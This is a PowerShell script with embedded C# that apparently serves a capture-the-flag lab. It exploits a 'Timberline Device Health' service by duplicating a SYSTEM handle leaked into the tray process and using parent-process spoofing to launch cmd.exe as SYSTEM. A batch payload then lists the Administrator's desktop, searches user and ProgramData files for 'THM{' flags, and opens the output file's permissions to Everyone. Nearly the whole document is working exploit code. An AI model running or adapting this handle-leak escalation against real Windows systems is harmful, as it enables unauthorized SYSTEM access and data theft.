# Timberline Device Health - leaked SYSTEM handle -> parent-process spoof -> SYSTEM
# Run as the standard user:  powershell -ExecutionPolicy Bypass -File Root.ps1

$log = "C:\ProgramData\Timberline Systems\Device Health\logs\TDHADEBUG.log"

Add-Type @"
using System;
using System.Runtime.InteropServices;
public class PS {
  [StructLayout(LayoutKind.Sequential)] public struct SH {
    public IntPtr Object; public IntPtr Pid; public IntPtr Handle; public uint Access;
    public ushort Bt; public ushort Type; public uint Attr; public uint Res; }
  [StructLayout(LayoutKind.Sequential,CharSet=CharSet.Unicode)] public struct SI {
    public int cb; public string a,b,c; public int d,e,f,g,h,i,j,k; public short l,m; public IntPtr n,o,p,q; }
  [StructLayout(LayoutKind.Sequential)] public struct SIEX { public SI si; public IntPtr lst; }
  [StructLayout(LayoutKind.Sequential)] public struct PI { public IntPtr hp,ht; public int pid,tid; }
  [DllImport("ntdll.dll")] static extern int NtQuerySystemInformation(int c,IntPtr i,int l,ref int r);
  [DllImport("kernel32.dll",SetLastError=true)] static extern IntPtr OpenProcess(uint a,bool i,int p);
  [DllImport("kernel32.dll",SetLastError=true)] static extern bool DuplicateHandle(IntPtr sp,IntPtr s,IntPtr tp,out IntPtr t,uint a,bool i,uint o);
  [DllImport("kernel32.dll")] static extern IntPtr GetCurrentProcess();
  [DllImport("kernel32.dll",SetLastError=true)] static extern int GetProcessId(IntPtr h);
  [DllImport("kernel32.dll")] static extern bool CloseHandle(IntPtr h);
  [DllImport("kernel32.dll",SetLastError=true)] static extern bool InitializeProcThreadAttributeList(IntPtr l,int c,int f,ref IntPtr s);
  [DllImport("kernel32.dll",SetLastError=true)] static extern bool UpdateProcThreadAttribute(IntPtr l,uint f,IntPtr a,IntPtr v,IntPtr s,IntPtr p,IntPtr r);
  [DllImport("kernel32.dll",SetLastError=true,CharSet=CharSet.Unicode)] static extern bool CreateProcess(string ap,System.Text.StringBuilder cl,IntPtr pa,IntPtr ta,bool ih,uint fl,IntPtr env,string dir,ref SIEX si,out PI pi);
  [DllImport("kernel32.dll")] static extern uint WaitForSingleObject(IntPtr h,uint ms);
  [DllImport("kernel32.dll")] static extern bool GetExitCodeProcess(IntPtr h,out uint c);
  public static int Run(int trayPid,int svcPid,string cmd){
    IntPtr hTray=OpenProcess(0x40,false,trayPid);
    if(hTray==IntPtr.Zero){Console.WriteLine("[-] open tray fail "+Marshal.GetLastWin32Error());return 0;}
    int len=0x10000,ret=0; IntPtr buf=Marshal.AllocHGlobal(len);
    while(NtQuerySystemInformation(0x40,buf,len,ref ret)==unchecked((int)0xC0000004)){Marshal.FreeHGlobal(buf);len*=2;buf=Marshal.AllocHGlobal(len);}
    long count=Marshal.ReadIntPtr(buf).ToInt64();
    long baseAddr=buf.ToInt64()+IntPtr.Size*2; int sz=Marshal.SizeOf(typeof(SH)); IntPtr parent=IntPtr.Zero;
    for(long k=0;k<count;k++){
      SH h=(SH)Marshal.PtrToStructure((IntPtr)(baseAddr+k*sz),typeof(SH));
      if(h.Pid.ToInt64()!=trayPid) continue;
      IntPtr dup;
      if(DuplicateHandle(hTray,h.Handle,GetCurrentProcess(),out dup,0,false,2)){
        if(GetProcessId(dup)==svcPid){parent=dup;break;} CloseHandle(dup);}
    }
    if(parent==IntPtr.Zero){Console.WriteLine("[-] leaked svchost handle not found in tray");return 0;}
    Console.WriteLine("[+] got SYSTEM handle, spawning child...");
    SIEX si=new SIEX(); si.si.cb=Marshal.SizeOf(typeof(SIEX)); IntPtr lp=IntPtr.Zero;
    InitializeProcThreadAttributeList(IntPtr.Zero,1,0,ref lp); si.lst=Marshal.AllocHGlobal(lp);
    InitializeProcThreadAttributeList(si.lst,1,0,ref lp);
    IntPtr pmem=Marshal.AllocHGlobal(IntPtr.Size); Marshal.WriteIntPtr(pmem,parent);
    UpdateProcThreadAttribute(si.lst,0,(IntPtr)0x00020000,pmem,(IntPtr)IntPtr.Size,IntPtr.Zero,IntPtr.Zero);
    PI pi; System.Text.StringBuilder sb=new System.Text.StringBuilder(cmd);
    bool ok=CreateProcess(@"C:\Windows\System32\cmd.exe",sb,IntPtr.Zero,IntPtr.Zero,false,0x08080000,IntPtr.Zero,null,ref si,out pi);
    if(!ok){Console.WriteLine("[-] CreateProcess fail err="+Marshal.GetLastWin32Error());return 0;}
    Console.WriteLine("[+] spawned pid "+pi.pid+", waiting for it to finish...");
    WaitForSingleObject(pi.hp,8000);
    uint ec=999; GetExitCodeProcess(pi.hp,out ec);
    Console.WriteLine("[*] child exit code = "+ec);
    return (int)pi.pid;
  }
}
"@

New-Item -ItemType Directory -Force -Path C:\Temp | Out-Null

# payload the SYSTEM child will run (clean .bat avoids CreateProcess quote issues)
$bat = @'
@echo off
echo STARTED > C:\Temp\marker.txt
whoami > C:\Temp\who.txt 2>&1
dir /a /b "C:\Users\Administrator\Desktop" > C:\Temp\admdesk.txt 2>nul
dir /s /b C:\Users\*.txt > C:\Temp\alltxt.txt 2>nul
findstr /s /i "THM{" C:\Users\* > C:\Temp\flag.txt 2>nul
findstr /s /i "THM{" C:\ProgramData\* >> C:\Temp\flag.txt 2>nul
icacls C:\Temp\flag.txt /grant Everyone:F >nul 2>&1
'@
Set-Content -Path C:\Temp\x.bat -Value $bat -Encoding ASCII

for ($try=1; $try -le 6; $try++) {
  Write-Host "[*] attempt $try : flipping debug switch"
  New-Item -ItemType File -Force -Path $log | Out-Null
  Start-Sleep -Seconds 5

  $svc = (Get-CimInstance Win32_Service -Filter "Name='TimberlineDHS'").ProcessId
  $tray = Get-CimInstance Win32_Process -Filter "Name='TimberlineHealthTray.exe'" |
          Where-Object { $_.CommandLine -match '/debug' } | Select-Object -First 1
  if (-not $svc -or -not $tray) { Write-Host "[-] svc/tray not ready yet"; continue }

  Write-Host "[*] svchost(SYSTEM) PID=$svc  tray(/debug) PID=$($tray.ProcessId)"
  Remove-Item C:\Temp\marker.txt,C:\Temp\who.txt,C:\Temp\root.txt,C:\Temp\find.txt -ErrorAction SilentlyContinue
  $cmd = 'C:\Windows\System32\cmd.exe /c C:\Temp\x.bat'
  $pid2 = [PS]::Run([int]$tray.ProcessId, [int]$svc, $cmd)
  if ($pid2 -ne 0) { Start-Sleep 7; if (Test-Path C:\Temp\marker.txt) { Write-Host "[+] child executed"; break } else { Write-Host "[-] child spawned but did not run the batch" } }
}

Write-Host "`n===== whoami ====="
if (Test-Path C:\Temp\who.txt)  { Get-Content C:\Temp\who.txt } else { Write-Host "(no who.txt - child did not run; re-run script)" }
Write-Host "`n===== Administrator Desktop ====="
if (Test-Path C:\Temp\admdesk.txt) { Get-Content C:\Temp\admdesk.txt }
Write-Host "`n===== files containing THM{ (the flag) ====="
$flag = if (Test-Path C:\Temp\flag.txt) { Get-Content C:\Temp\flag.txt } else { $null }
if ($flag) { $flag }
else { Write-Host "(nothing matched THM{ - all .txt files under C:\Users below:)"; if (Test-Path C:\Temp\alltxt.txt) { Get-Content C:\Temp\alltxt.txt } }
